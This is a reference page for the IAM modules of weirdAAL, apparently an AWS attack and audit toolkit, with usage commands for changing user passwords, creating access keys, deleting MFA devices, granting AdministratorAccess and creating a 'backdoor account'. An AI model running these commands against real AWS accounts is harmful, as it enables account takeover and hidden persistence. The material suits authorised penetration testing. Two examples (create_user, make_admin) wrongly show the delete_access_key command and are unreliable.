# Functions

**module\_iam\_change\_user\_console_password**(*text)

change the console password for the specified user  
`python3 weirdAAL.py -m iam_change_user_console_password -a 'python','HackTh3Planet!' -t yolo`

**module\_iam\_check\_root\_account**()

runs get\_account\_summary, list\_users, for each user list\_login\_profiles() & list\_mfa_devices()  
`python3 weirdAAL.py -m iam_check_root_account -t yolo`

**module\_iam\_create\_access\_key**(*text)

create an access key for specfied user  
`python3 weirdAAL.py -m iam_create_access_key -a 'python' -t yolo`

**module\_iam\_create_user**(*text)

create a IAM user with the specified username  
`python3 weirdAAL.py -m iam_delete_access_key -a 'urpwned' -t yolo`

**module\_iam\_delete\_access\_key**(*text)

delete the specified access key for a specified user username,accesskeyid  
`python3 weirdAAL.py -m iam_delete_access_key -a 'python','AKIAEXAMPLEQ' -t yolo`

**module\_iam\_delete\_mfa\_device**(*text)

delete specified MFA device for specified user - username,serialnum  
`python3 weirdAAL.py -m iam_delete_mfa_device -a 'python','arn:aws:iam::XXXXXXXXX:mfa/python' -t yolo`

**module\_iam\_get\_account\_summary**()

Get account summmary for current user get\_account\_summary()  
`python3 weirdAAL.py -m iam_get_account_summary -t yolo`

**module\_iam\_get\_password\_policy**()

runs IAM get\_account\_password_policy for the current user  
`python3 weirdAAL.py -m iam_get_password_policy -t yolo`

**module\_iam\_list\_mfa\_device**(*text)

List MFA device for specified user  
`python3 weirdAAL.py -m iam_list_mfa_device -a python -t yolo`

**module\_iam\_make_admin**(*text)

attach the admin policy \['arn:aws:iam::aws:policy/AdministratorAccess'\] to the specified user  
`python3 weirdAAL.py -m iam_delete_access_key -a 'urpwned' -t yolo`

**module\_iam\_make\_backdoor\_account**(*text)

calls the following functions:  
```
iam_create_user(username)
iam_make_admin(username)
iam_create_user_console_password(username, password)
iam_create_access_key(username)
```
`python3 weirdAAL.py -m iam_make_backdoor_account -a 'secureyershit','HackTh3Planet!' -t yolo`